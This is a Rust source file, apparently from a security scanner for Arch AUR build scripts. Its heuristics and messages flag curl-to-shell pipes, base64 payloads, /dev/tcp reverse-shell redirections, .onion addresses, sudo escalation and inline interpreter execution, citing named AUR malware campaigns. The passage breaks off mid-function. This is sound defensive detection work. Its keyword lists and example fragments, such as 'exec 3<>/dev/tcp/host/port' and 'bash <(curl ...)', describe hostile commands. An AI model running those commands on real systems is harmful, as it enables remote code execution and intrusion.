const PIP_VALUE_TAKING_FLAGS: &[&str] = &[
    "--index-url",
    "--extra-index-url",
    "--find-links",
    "--cache-dir",
    "--target",
    "-r",
    "--requirement",
    "-c",
    "--constraint",
];

/// npm/pnpm/bun/pip install of a named external package (Atomic Arch
/// pattern). Bare `npm ci`/`npm install` (no package arg, just flags) is
/// fine -- that installs from an existing package.json/requirements.txt,
/// the normal way a JS/Python project pulls in its own declared
/// dependencies mid-build. FP: legit global CLI installs - review only.
pub(crate) fn foreign_pkg_manager_install_line(line: &str) -> bool {
    // gem has no verified value-taking-flag list, so every `-`-prefixed
    // token there is (safely) assumed boolean.
    const PATTERNS: &[(&str, &[&str])] = &[
        ("npm install ", NPM_VALUE_TAKING_FLAGS),
        ("npm i ", NPM_VALUE_TAKING_FLAGS),
        ("pnpm add ", NPM_VALUE_TAKING_FLAGS),
        ("pnpm install ", NPM_VALUE_TAKING_FLAGS),
        ("pnpm i ", NPM_VALUE_TAKING_FLAGS),
        ("bun install ", NPM_VALUE_TAKING_FLAGS),
        ("bun add ", NPM_VALUE_TAKING_FLAGS),
        ("yarn add ", NPM_VALUE_TAKING_FLAGS),
        ("pip install ", PIP_VALUE_TAKING_FLAGS),
        ("pip3 install ", PIP_VALUE_TAKING_FLAGS),
        ("gem install ", &[]),
    ];
    let l = line.trim();
    if l.starts_with('#') {
        return false;
    }
    let lower = l.to_lowercase();
    for (p, value_flags) in PATTERNS {
        if let Some(idx) = lower.find(p) {
            // Slice the lowercased copy: `idx` is an offset in `lower`,
            // and to_lowercase can change byte lengths (e.g. İ), so
            // reusing it on the original line can land mid-char and
            // panic. The token checks below are ASCII-only anyway.
            let rest = &lower[idx + p.len()..];
            let mut tokens = rest.split_whitespace().peekable();
            let mut first_pkg_tok = None;
            while let Some(tok) = tokens.next() {
                if tok.starts_with('-') {
                    let flag = tok.split('=').next().unwrap_or(tok);
                    if !tok.contains('=') && value_flags.contains(&flag) {
                        tokens.next(); // consume this flag's value
                    }
                    continue;
                }
                first_pkg_tok = Some(tok);
                break;
            }
            if let Some(tok) = first_pkg_tok
                && !tok.starts_with('.')
                && !tok.starts_with('/')
            {
                return true;
            }
        }
    }
    false
}

/// cargo/go value-taking flags: without consuming their values, a
/// `--root "$pkgdir"/usr` or `-ldflags "-s -w"` argument would be
/// mistaken for the package name (and the real one after it missed).
const CARGO_VALUE_TAKING_FLAGS: &[&str] = &[
    "--root",
    "--index",
    "--registry",
    "--target",
    "--path",
    "-j",
    "--jobs",
];
// Tokens arrive pre-lowercased (the line is lowercased first), so the
// entries must be lowercase too: a `-C` entry can never match, its
// value is then mistaken for the package name, and the real remote
// target behind it escapes the scan.
const GO_VALUE_TAKING_FLAGS: &[&str] = &["-c", "-o", "-ldflags", "-mod", "-p"];

/// `cargo install`/`go install` of a named remote crate/module --
/// fetches and builds arbitrary upstream code outside pacman's view
/// mid-build. Local targets (`cargo install --path .`, `go install
/// ./...`) and short in-module names are the normal packaging flow and
/// stay clean; a domain-ish or `@version` target is a remote fetch.
pub(crate) fn toolchain_install_line(line: &str) -> bool {
    let l = line.trim();
    if l.starts_with('#') {
        return false;
    }
    let lower = l.to_lowercase();
    let (pattern, value_flags, remote_only) = if lower.contains("cargo install ") {
        ("cargo install ", CARGO_VALUE_TAKING_FLAGS, false)
    } else if lower.contains("go install ") {
        ("go install ", GO_VALUE_TAKING_FLAGS, true)
    } else {
        return false;
    };
    let idx = lower.find(pattern).unwrap_or(0);
    let rest = &lower[idx + pattern.len()..];
    let mut tokens = rest.split_whitespace().peekable();
    let mut first_pkg_tok = None;
    while let Some(tok) = tokens.next() {
        if tok.starts_with('-') {
            let flag = tok.split('=').next().unwrap_or(tok);
            if !tok.contains('=') && value_flags.contains(&flag) {
                tokens.next(); // consume this flag's value
            }
            continue;
        }
        first_pkg_tok = Some(tok);
        break;
    }
    let Some(tok) = first_pkg_tok else {
        return false;
    };
    if tok.starts_with('.') || tok.starts_with('/') {
        return false;
    }
    if !remote_only {
        // cargo install <name> always resolves the crate from the
        // registry when it isn't a local path.
        return true;
    }
    // go install: only a remote module spec is a fetch. `@version` and
    // domain-shaped paths (github.com/x/y) are unambiguous; a short
    // single word may be a local in-module package, so stay quiet.
    tok.contains('@') || tok.contains('.')
}

#[cfg(test)]
pub(crate) fn is_foreign_pkg_manager_install(source: &str) -> bool {
    source.lines().any(foreign_pkg_manager_install_line)
}

pub(crate) fn line_of_toolchain_install(source: &str) -> Option<usize> {
    source
        .lines()
        .position(toolchain_install_line)
        .map(|i| i + 1)
}

pub(crate) fn line_of_foreign_pkg_manager_install(source: &str) -> Option<usize> {
    source
        .lines()
        .position(foreign_pkg_manager_install_line)
        .map(|i| i + 1)
}

/// sudo/pkexec/doas inside PKGBUILD/.install (makepkg is unprivileged).
/// openconnect-sso 2026 ran `validator` via sudo during packaging.
pub(crate) fn sudo_escalation_line(line: &str) -> bool {
    let l = line.trim();
    if l.starts_with('#') {
        return false;
    }
    let lower = l.to_lowercase();
    ["sudo ", "sudo\t", "pkexec ", "doas "]
        .iter()
        .any(|p| lower.contains(p))
}

#[cfg(test)]
pub(crate) fn is_sudo_escalation(source: &str) -> bool {
    source.lines().any(sudo_escalation_line)
}

pub(crate) fn line_of_sudo_escalation(source: &str) -> Option<usize> {
    source.lines().position(sudo_escalation_line).map(|i| i + 1)
}

/// Hardcoded .onion address (Atomic Arch / openconnect-sso stage2 used Tor).
pub(crate) fn onion_address_line(line: &str) -> bool {
    let l = line.trim();
    if l.starts_with('#') {
        return false;
    }
    l.to_lowercase().contains(".onion")
}

#[cfg(test)]
pub(crate) fn is_onion_address(source: &str) -> bool {
    source.lines().any(onion_address_line)
}

pub(crate) fn line_of_onion_address(source: &str) -> Option<usize> {
    source.lines().position(onion_address_line).map(|i| i + 1)
}

/// eval "$(curl/wget ...)" / backticks - remote code without a pipe.
/// Bare eval of local vars is fine and not flagged.
pub(crate) fn eval_remote_exec_line(line: &str) -> bool {
    let l = line.trim();
    if l.starts_with('#') {
        return false;
    }
    let lower = l.to_lowercase();
    let Some(idx) = lower.find("eval") else {
        return false;
    };
    let after = &lower[idx..];
    let has_subshell = after.contains("$(") || after.contains('`');
    has_subshell && (after.contains("curl") || after.contains("wget"))
}

#[cfg(test)]
pub(crate) fn is_eval_remote_exec(source: &str) -> bool {
    source.lines().any(eval_remote_exec_line)
}

pub(crate) fn line_of_eval_remote_exec(source: &str) -> Option<usize> {
    source
        .lines()
        .position(eval_remote_exec_line)
        .map(|i| i + 1)
}

/// python -c with exec/eval/os.system/subprocess/os.popen (shell-heuristic dodge).
pub(crate) fn python_inline_exec_line(line: &str) -> bool {
    let l = line.trim();
    if l.starts_with('#') {
        return false;
    }
    let lower = l.to_lowercase();
    let has_python_c =
        (lower.contains("python ") || lower.contains("python3 ") || lower.contains("python2 "))
            && lower.contains(" -c");
    if !has_python_c {
        return false;
    }
    ["exec(", "eval(", "os.system(", "subprocess.", "os.popen("]
        .iter()
        .any(|p| lower.contains(p))
}

#[cfg(test)]
pub(crate) fn is_python_inline_exec(source: &str) -> bool {
    source.lines().any(python_inline_exec_line)
}

pub(crate) fn line_of_python_inline_exec(source: &str) -> Option<usize> {
    source
        .lines()
        .position(python_inline_exec_line)
        .map(|i| i + 1)
}

/// `perl -e`/`-E` with a suspicious payload (fallback if AST misses).
pub(crate) fn perl_inline_exec_line(line: &str) -> bool {
    let l = line.trim();
    if l.starts_with('#') {
        return false;
    }
    let lower = l.to_lowercase();
    let has_perl_e = (lower.contains("perl ") || lower.contains("/perl "))
        && (lower.contains(" -e")
            || lower.contains(" -e'")
            || lower.contains(" -e\"")
            || lower.contains(" -e ")
            || lower.contains(" -e=")
            || lower.contains(" -E")
            || lower.contains(" -ne")
            || lower.contains(" -pe")
            || lower.contains(" -ee"));
    if !has_perl_e {
        return false;
    }
    [
        "system(", "system ", "exec(", "exec ", "qx/", "qx(", "qx'", "qx\"", "open(", "socket(",
        "inet_", "lwp::", "www::", "curl", "wget", "/bin/sh", "bash", "base64", "eval(", "eval ",
    ]
    .iter()
    .any(|p| lower.contains(p))
        || lower.len() > 180
}

#[cfg(test)]
pub(crate) fn is_perl_inline_exec(source: &str) -> bool {
    source.lines().any(perl_inline_exec_line)
}

pub(crate) fn line_of_perl_inline_exec(source: &str) -> Option<usize> {
    source
        .lines()
        .position(perl_inline_exec_line)
        .map(|i| i + 1)
}

/// ruby -e with process/network control (fallback if AST misses).
pub(crate) fn ruby_inline_exec_line(line: &str) -> bool {
    let l = line.trim();
    if l.starts_with('#') {
        return false;
    }
    let lower = l.to_lowercase();
    let has = (lower.contains("ruby ") || lower.contains("/ruby "))
        && (lower.contains(" -e")
            || lower.contains("-e ")
            || lower.contains("-e'")
            || lower.contains("-e\""));
    if !has {
        return false;
    }
    let needles: &[&str] = &[
        "system(", "system ", "exec(", "exec ", "open(", "socket", "net::", "open-uri", "eval(",
        "eval ", "curl", "wget", "/bin/sh", "bash", "base64", "%x",
    ];
    if needles.iter().any(|p| lower.contains(p)) || lower.contains('`') {
        return true;
    }
    lower.len() > 180
}

pub(crate) fn line_of_ruby_inline_exec(source: &str) -> Option<usize> {
    source
        .lines()
        .position(ruby_inline_exec_line)
        .map(|i| i + 1)
}

/// node -e / nodejs -e (fallback if AST misses).
pub(crate) fn node_inline_exec_line(line: &str) -> bool {
    let l = line.trim();
    if l.starts_with('#') {
        return false;
    }
    let lower = l.to_lowercase();
    let has = (lower.contains("node ") || lower.contains("nodejs ") || lower.contains("/node "))
        && (lower.contains(" -e")
            || lower.contains(" -p")
            || lower.contains(" --eval")
            || lower.contains(" --print"));
    if !has {
        return false;
    }
    let needles: &[&str] = &[
        "child_process",
        "exec(",
        "execsync",
        "spawn(",
        "spawnsync",
        "eval(",
        "function(",
        "require(",
        "net.",
        "http.",
        "https.",
        "fs.",
        "curl",
        "wget",
        "/bin/sh",
        "base64",
    ];
    needles.iter().any(|p| lower.contains(p)) || lower.len() > 180
}

pub(crate) fn line_of_node_inline_exec(source: &str) -> Option<usize> {
    source
        .lines()
        .position(node_inline_exec_line)
        .map(|i| i + 1)
}

/// lua -e / luajit -e (fallback if AST misses).
pub(crate) fn lua_inline_exec_line(line: &str) -> bool {
    let l = line.trim();
    if l.starts_with('#') {
        return false;
    }
    let lower = l.to_lowercase();
    let has = (lower.contains("lua ") || lower.contains("luajit ") || lower.contains("/lua "))
        && lower.contains(" -e");
    if !has {
        return false;
    }
    let needles: &[&str] = &[
        "os.execute",
        "io.popen",
        "load(",
        "loadstring",
        "dofile",
        "socket",
        "http",
        "curl",
        "wget",
        "/bin/sh",
        "base64",
    ];
    needles.iter().any(|p| lower.contains(p)) || lower.len() > 180
}

pub(crate) fn line_of_lua_inline_exec(source: &str) -> Option<usize> {
    source.lines().position(lua_inline_exec_line).map(|i| i + 1)
}

/// sh/bash/dash/ash -c with suspicious payload (fallback if AST misses).
pub(crate) fn shell_c_line(line: &str) -> bool {
    let l = line.trim();
    if l.starts_with('#') {
        return false;
    }
    let lower = l.to_lowercase();
    let has_shell_c = lower.contains("sh -c")
        || lower.contains("bash -c")
        || lower.contains("dash -c")
        || lower.contains("ash -c")
        || lower.contains("zsh -c")
        || lower.contains("/bin/sh -c")
        || lower.contains("/bin/bash -c")
        || lower.contains("/usr/bin/sh -c")
        || lower.contains("/usr/bin/bash -c");
    if !has_shell_c {
        return false;
    }
    lower.contains("base64")
        || lower.contains("eval")
        || lower.contains("curl")
        || lower.contains("wget")
        || lower.contains("/dev/tcp")
        || lower.contains("mkfifo")
        || lower.contains("python -c")
        || lower.contains("python3 -c")
        || lower.contains("perl -e")
        || lower.contains("openssl")
        || lower.contains("xxd")
        || lower.len() > 160
}

pub(crate) fn line_of_shell_c(source: &str) -> Option<usize> {
    source.lines().position(shell_c_line).map(|i| i + 1)
}

/// openssl decrypt at build time (obfuscated payload; needs baked-in key).
pub(crate) fn openssl_decrypt_line(line: &str) -> bool {
    let l = line.trim();
    if l.starts_with('#') {
        return false;
    }
    let lower = l.to_lowercase();
    lower.contains("openssl")
        && lower.contains(" -d")
        && (lower.contains("enc")
            || lower.contains("aes")
            || lower.contains("des")
            || lower.contains("cipher"))
}

#[cfg(test)]
pub(crate) fn is_openssl_decrypt(source: &str) -> bool {
    source.lines().any(openssl_decrypt_line)
}

pub(crate) fn line_of_openssl_decrypt(source: &str) -> Option<usize> {
    source.lines().position(openssl_decrypt_line).map(|i| i + 1)
}

/// Line fallback for top_level_command_substitution if AST fails.
/// Brace-depth proxy for "outside function body"; function-open lines skipped.
pub(crate) fn top_level_command_substitution_line(source: &str) -> Option<usize> {
    let mut depth: i32 = 0;
    for (i, line) in source.lines().enumerate() {
        let l = line.trim();
        if l.starts_with('#') {
            continue;
        }
        let opens_function = l.ends_with('{') && l.contains("()");
        if depth == 0 && !opens_function && (line.contains('`') || line.contains("$(")) {
            return Some(i + 1);
        }
        depth += line.matches('{').count() as i32 - line.matches('}').count() as i32;
    }
    None
}

/// Suspicious = heuristic (possible FP). ConfirmedIoc = exact campaign match (low FP).
#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub(crate) enum Severity {
    Suspicious,
    ConfirmedIoc,
}

#[derive(Clone, Debug)]
pub(crate) struct Finding {
    /// 1-indexed line number the pattern matched on; 0 if not line-specific.
    pub(crate) line: usize,
    pub(crate) message: String,
    pub(crate) severity: Severity,
}

/// Every line `check` flags, not just the first: reruns the first-match
/// check on the source with already-flagged lines blanked in place (same
/// length, line count preserved), collecting each hit's 1-indexed line.
/// Only for checks whose verdicts stay valid when a matched line is
/// blanked: the per-line heuristics (and heredoc headers, whose bodies
/// stay put) qualify; nothing else runs on the masked text.
fn all_matches(source: &str, check: fn(&str) -> Option<usize>) -> Vec<usize> {
    let mut src = source.to_string();
    let mut hits: Vec<usize> = Vec::new();
    for _ in 0..source.lines().count() {
        let Some(n) = check(&src) else {
            break;
        };
        if hits.contains(&n) {
            break; // same line twice: check is not converging, bail safe
        }
        hits.push(n);
        let mut blanked = String::with_capacity(src.len());
        for (i, line) in src.lines().enumerate() {
            if i + 1 == n {
                blanked.push_str(&" ".repeat(line.len()));
            } else {
                blanked.push_str(line);
            }
            blanked.push('\n');
        }
        if !src.ends_with('\n') {
            blanked.pop();
        }
        src = blanked;
    }
    hits.sort_unstable();
    hits.dedup();
    hits
}

/// Same masking rerun for the (line, name) IOC checks.
fn all_ioc_matches<T: Copy + PartialEq>(
    source: &str,
    check: fn(&str) -> Option<(usize, T)>,
) -> Vec<(usize, T)> {
    let mut src = source.to_string();
    let mut hits: Vec<(usize, T)> = Vec::new();
    for _ in 0..source.lines().count() {
        let Some((n, tag)) = check(&src) else {
            break;
        };
        if hits.iter().any(|(l, _)| *l == n) {
            break;
        }
        hits.push((n, tag));
        let mut blanked = String::with_capacity(src.len());
        for (i, line) in src.lines().enumerate() {
            if i + 1 == n {
                blanked.push_str(&" ".repeat(line.len()));
            } else {
                blanked.push_str(line);
            }
            blanked.push('\n');
        }
        if !src.ends_with('\n') {
            blanked.pop();
        }
        src = blanked;
    }
    hits.sort_by_key(|(l, _)| *l);
    hits.dedup_by_key(|(l, _)| *l);
    hits
}

/// AST matches (now all of them) plus every line-heuristic fallback hit,
/// merged into one sorted, deduplicated line list.
fn merged_lines(
    mut ast: Vec<usize>,
    source: &str,
    line_fallbacks: &[fn(&str) -> Option<usize>],
) -> Vec<usize> {
    for fallback in line_fallbacks {
        ast.extend(all_matches(source, *fallback));
    }
    ast.sort_unstable();
    ast.dedup();
    ast
}

/// Run all heuristics on PKGBUILD or .install; empty = clean.
pub(crate) fn scan_pkgbuild_source(source: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    for line in merged_lines(crate::bash_ast::curl_pipe_shell(source), source, &[line_of_curl_pipe_shell]) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "downloads and pipes a remote script straight into a shell (curl/wget | sh)"
                .to_string(),
        });
    }
    for line in all_matches(source, line_of_base64_decode) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "decodes a base64 blob (possible obfuscated payload)".to_string(),
        });
    }
    for line in all_matches(source, line_of_chmod_777) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "sets world-writable/executable permissions (chmod 777)".to_string(),
        });
    }
    for line in all_matches(source, line_of_raw_ipv4) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "fetches from or references a hardcoded raw IP address instead of a domain"
                .to_string(),
        });
    }
    for line in all_matches(source, line_of_hex_escape_payload) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "contains a long run of \\xHH hex-escape sequences (possible encoded/obfuscated payload)".to_string(),
        });
    }
    for line in all_matches(source, line_of_paste_site_fetch) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "fetches from a paste-dump site (pastebin/hastebin/dpaste/ix.io/...) - the delivery mechanism used by the 2018 acroread/balz/minergate AUR takeover".to_string(),
        });
    }
    for line in all_matches(source, line_of_compromised_marker) {
        findings.push(Finding {
            line,
            severity: Severity::ConfirmedIoc,
            message: "references 'compromised.txt' - the exact marker file dropped by the 2018 acroread/balz/minergate AUR takeover".to_string(),
        });
    }
    findings.extend(known_ioc_findings(source));
    for line in all_matches(source, line_of_foreign_pkg_manager_install) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "installs a named external package via npm/pnpm/bun/yarn/pip/gem mid-build - worth a quick check that the package name is one you'd expect; this general technique (not necessarily this specific package) is how the Atomic Arch AUR campaign smuggled in its payload".to_string(),
        });
    }
    for line in all_matches(source, line_of_toolchain_install) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "installs a named remote crate/module via cargo/go install mid-build - fetches and builds upstream code outside pacman's view; local targets (--path ., ./...) are the normal packaging flow and don't trigger this".to_string(),
        });
    }
    for line in all_matches(source, line_of_interp_process_subst) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "feeds a curl/wget process substitution straight to a shell/interpreter (bash <(curl ...)) - runs fetched remote content with neither a pipe nor a command substitution for the other checks to key on".to_string(),
        });
    }
    for line in all_matches(source, line_of_fetch_piped_to_interpreter) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "downloads and pipes a remote script straight into an interpreter (curl/wget | python3/perl/node/...) - remote code execution with no shell in the pipeline".to_string(),
        });
    }
    for line in all_matches(source, line_of_decompress_pipe_shell) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "decompresses a bundled/compressed blob and pipes it straight into a shell or interpreter (gunzip/zstd -d/unzip -p/tar -xO | sh) - same inline-payload role as base64 -d | sh, just compressed instead of encoded".to_string(),
        });
    }
    for line in all_matches(source, line_of_dev_tcp) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "opens a raw TCP/UDP channel via bash /dev/tcp//dev/udp redirection (exec 3<>/dev/tcp/host/port) - classic reverse-shell/download primitive; no legit build step needs it".to_string(),
        });
    }
    for line in all_matches(source, line_of_shell_heredoc_exec) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "runs a here-document through a shell, or a heredoc body that fetches/decodes remote content (bash <<EOF ... curl ... EOF) - the fetch and the execution live on different lines, so per-line checks never see them together".to_string(),
        });
    }
    for line in merged_lines(crate::bash_ast::sudo_escalation(source), source, &[line_of_sudo_escalation]) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "invokes sudo/pkexec/doas from inside the build script - makepkg builds unprivileged on purpose, so this escalates privilege mid-build; the exact mechanism reported in the openconnect-sso-anchored AUR wave (Jul/Aug 2026)".to_string(),
        });
    }
    for line in all_matches(source, line_of_onion_address) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "references a .onion address - legitimate PKGBUILDs don't hardcode Tor hidden-service addresses; matches the Tor-backed second-stage delivery reused across the June 2026 and Jul/Aug 2026 AUR campaigns".to_string(),
        });
    }
    for line in merged_lines(crate::bash_ast::eval_remote_exec(source), source, &[line_of_eval_remote_exec]) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "runs `eval` on a curl/wget command substitution - executes fetched remote content without a literal pipe-into-shell to grep for".to_string(),
        });
    }
    for line in merged_lines(crate::bash_ast::python_inline_exec(source), source, &[line_of_python_inline_exec]) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "python -c snippet execs/evals content inline - a python-flavored obfuscated-execution pattern".to_string(),
        });
    }
    for line in merged_lines(crate::bash_ast::perl_inline_exec(source), source, &[line_of_perl_inline_exec]) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "perl -e/-E snippet with process/network control (system/exec/qx/socket/...) - same obfuscated-execution role as python -c".to_string(),
        });
    }
    for line in merged_lines(crate::bash_ast::ruby_inline_exec(source), source, &[line_of_ruby_inline_exec]) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "ruby -e snippet with process/network control (system/exec/%x/open-uri/...)"
                .to_string(),
        });
    }
    for line in merged_lines(crate::bash_ast::node_inline_exec(source), source, &[line_of_node_inline_exec]) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "node -e snippet with child_process/eval/net (obfuscated execution)"
                .to_string(),
        });
    }
    for line in merged_lines(crate::bash_ast::lua_inline_exec(source), source, &[line_of_lua_inline_exec]) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "lua -e snippet with os.execute/io.popen/load (obfuscated execution)"
                .to_string(),
        });
    }
    for line in merged_lines(crate::bash_ast::shell_c_exec(source), source, &[line_of_shell_c]) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "sh/bash -c with suspicious payload (possible obfuscated execution hidden inside -c string)".to_string(),
        });
    }
    for line in all_matches(source, line_of_openssl_decrypt) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "decrypts a bundled blob with openssl (possible obfuscated payload, same role as base64 -d)".to_string(),
        });
    }
    for line in merged_lines(crate::bash_ast::decode_pipe_shell(source), source, &[line_of_base64_pipe_shell, line_of_xxd_pipe_shell]) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "decodes a base64/hex-encoded blob and pipes it straight into a shell (base64 -d | sh / xxd -r -p | bash) - same obfuscated-execution role as curl|sh, just an inline-stashed payload instead of a network fetch".to_string(),
        });
    }
    for line in merged_lines(crate::bash_ast::source_process_subst_remote(source), source, &[line_of_source_process_subst]) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "sources a curl/wget process substitution (source <(curl ...)) - runs fetched remote content with neither a literal pipe nor a command substitution for the other checks to key on".to_string(),
        });
    }
    for line in merged_lines(crate::bash_ast::top_level_command_substitution(source), source, &[top_level_command_substitution_line]) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "command substitution ($(...) or `...`) outside any function - this runs the instant ANYTHING sources the PKGBUILD (makepkg --printsrcinfo, an AUR helper's metadata read, ...), not just during build(); often just a stray markdown-code-span backtick pasted into a field like pkgdesc, but treated the same either way since the effect is identical".to_string(),
        });
    }
    for line in all_matches(source, line_of_decoy_tool_binary) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "installs an executable under a generic build-tool name (linter/hasher/minifier/validator/...) - the payload-disguise technique used across the early-August 2026 AUR wave (see KNOWN_COMPROMISED_AUR_PACKAGES)".to_string(),
        });
    }
    for line in all_matches(source, line_of_sandbox_evasion) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "checks TracerPid/proc-self-status or probes LD_PRELOAD/LD_LIBRARY_PATH - common anti-debugger/anti-sandbox fingerprinting".to_string(),
        });
    }
    findings.extend(hidden_char_finding(source));
    findings
}

/// Line-only scan for Makefiles / shell scripts (no bash AST — make
/// syntax would false-positive). Same IOCs that matter when the payload
/// is hidden outside PKGBUILD.
fn scan_support_file_source(source: &str) -> Vec<Finding> {
    let mut findings = Vec::new();
    // `curl ... \` + `| sh` on the next line is one command to make.
    let joined = join_continuations(source);
    let source = joined.as_str();
    for line in all_matches(source, line_of_curl_pipe_shell) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "downloads and pipes a remote script straight into a shell (curl/wget | sh)"
                .to_string(),
        });
    }
    let mut decode_pipe = all_matches(source, line_of_base64_pipe_shell);
    decode_pipe.extend(all_matches(source, line_of_xxd_pipe_shell));
    if decode_pipe.is_empty() {
        for line in all_matches(source, line_of_base64_decode) {
            findings.push(Finding {
                line,
                severity: Severity::Suspicious,
                message: "decodes a base64 blob (possible obfuscated payload)".to_string(),
            });
        }
    } else {
        for line in decode_pipe {
            findings.push(Finding {
                line,
                severity: Severity::Suspicious,
                message: "decodes a base64/hex-encoded blob and pipes it straight into a shell (base64 -d | sh / xxd -r -p | bash) - same obfuscated-execution role as curl|sh, just an inline-stashed payload instead of a network fetch"
                    .to_string(),
            });
        }
    }
    for line in all_matches(source, line_of_raw_ipv4) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "fetches from or references a hardcoded raw IP address instead of a domain"
                .to_string(),
        });
    }
    for line in all_matches(source, line_of_paste_site_fetch) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "fetches from a paste-dump site (pastebin/hastebin/dpaste/ix.io/...)"
                .to_string(),
        });
    }
    for line in all_matches(source, line_of_compromised_marker) {
        findings.push(Finding {
            line,
            severity: Severity::ConfirmedIoc,
            message: "references 'compromised.txt' - marker from the 2018 AUR takeover".to_string(),
        });
    }
    for line in all_matches(source, line_of_onion_address) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "references a .onion address".to_string(),
        });
    }
    for line in all_matches(source, line_of_chmod_777) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "sets world-writable/executable permissions (chmod 777)".to_string(),
        });
    }
    for line in all_matches(source, line_of_hex_escape_payload) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "contains a long run of \\xHH hex-escape sequences".to_string(),
        });
    }
    for line in all_matches(source, line_of_sandbox_evasion) {
        findings.push(Finding {
            line,
            severity: Severity::Suspicious,
            message: "checks TracerPid/proc-self-status or probes LD_PRELOAD/LD_LIBRARY_PATH"
                .to_string(),
        });
    }
    for (check, message) in SUPPORT_LINE_CHECKS {
        for line in all_matches(source, *check) {
            findings.push(Finding {
                line,
                severity: Severity::Suspicious,
                message: (*message).to_string(),
            });
        }
    }
    findings.extend(known_ioc_findings(source));
    findings.extend(hidden_char_finding(source));
    findings
}

type LineCheck = fn(&str) -> Option<usize>;

/// Line-only checks shared with the PKGBUILD scan (same wording as there).
const SUPPORT_LINE_CHECKS: &[(LineCheck, &str)] = &[
    (
        line_of_eval_remote_exec,
        "runs `eval` on a curl/wget command substitution - executes fetched remote content without a literal pipe-into-shell to grep for",
    ),
    (
        line_of_source_process_subst,
        "sources a curl/wget process substitution (source <(curl ...)) - runs fetched remote content with neither a literal pipe nor a command substitution for the other checks to key on",
    ),
    (
        line_of_python_inline_exec,
        "python -c snippet execs/evals content inline - a python-flavored obfuscated-execution pattern",
    ),
    (
        line_of_perl_inline_exec,
        "perl -e/-E snippet with process/network control (system/exec/qx/socket/...) - same obfuscated-execution role as python -c",
    ),
    (
        line_of_ruby_inline_exec,
        "ruby -e snippet with process/network control (system/exec/%x/open-uri/...)",
    ),
    (
        line_of_node_inline_exec,
        "node -e snippet with child_process/eval/net (obfuscated execution)",
    ),
    (
        line_of_lua_inline_exec,
        "lua -e snippet with os.execute/io.popen/load (obfuscated execution)",
    ),
    (
        line_of_shell_c,
        "sh/bash -c with suspicious payload (possible obfuscated execution hidden inside -c string)",
    ),
    (
        line_of_openssl_decrypt,
        "decrypts a bundled blob with openssl (possible obfuscated payload, same role as base64 -d)",
    ),
    (
        line_of_sudo_escalation,
        "invokes sudo/pkexec/doas from inside the build - makepkg builds unprivileged on purpose, so this escalates privilege mid-build",
    ),
    (
        line_of_foreign_pkg_manager_install,
        "installs a named external package via npm/pnpm/bun/yarn/pip/gem mid-build - worth a quick check that the package name is one you'd expect",
    ),
    (
        line_of_toolchain_install,
        "installs a named remote crate/module via cargo/go install mid-build - fetches and builds upstream code outside pacman's view; local targets (--path ., ./...) are the normal packaging flow and don't trigger this",
    ),
    (
        line_of_interp_process_subst,
        "feeds a curl/wget process substitution straight to a shell/interpreter (bash <(curl ...)) - runs fetched remote content with neither a pipe nor a command substitution for the other checks to key on",
    ),
    (
        line_of_fetch_piped_to_interpreter,
        "downloads and pipes a remote script straight into an interpreter (curl/wget | python3/perl/node/...) - remote code execution with no shell in the pipeline",
    ),
    (
        line_of_decompress_pipe_shell,
        "decompresses a bundled/compressed blob and pipes it straight into a shell or interpreter (gunzip/zstd -d/unzip -p/tar -xO | sh) - same inline-payload role as base64 -d | sh, just compressed instead of encoded",
    ),
    (
        line_of_dev_tcp,
        "opens a raw TCP/UDP channel via bash /dev/tcp//dev/udp redirection (exec 3<>/dev/tcp/host/port) - classic reverse-shell/download primitive; no legit build step needs it",
    ),
    (
        line_of_shell_heredoc_exec,
        "runs a here-document through a shell, or a heredoc body that fetches/decodes remote content (bash <<EOF ... curl ... EOF) - the fetch and the execution live on different lines, so per-line checks never see them together",
    ),
    (
        line_of_decoy_tool_binary,
        "installs an executable under a generic build-tool name (linter/hasher/minifier/validator/...) - the payload-disguise technique used across the early-August 2026 AUR wave",
    ),
];

/// Join `\`-continued lines into the first one. The swallowed lines stay
/// empty, so line numbers do not move.
fn join_continuations(source: &str) -> String {
    let mut out = String::with_capacity(source.len());
    let mut acc = String::new();
    let mut swallowed = 0usize;
    for line in source.lines() {
        let t = line.trim_end();
        let slashes = t.chars().rev().take_while(|&c| c == '\\').count();
        if slashes % 2 == 1 {
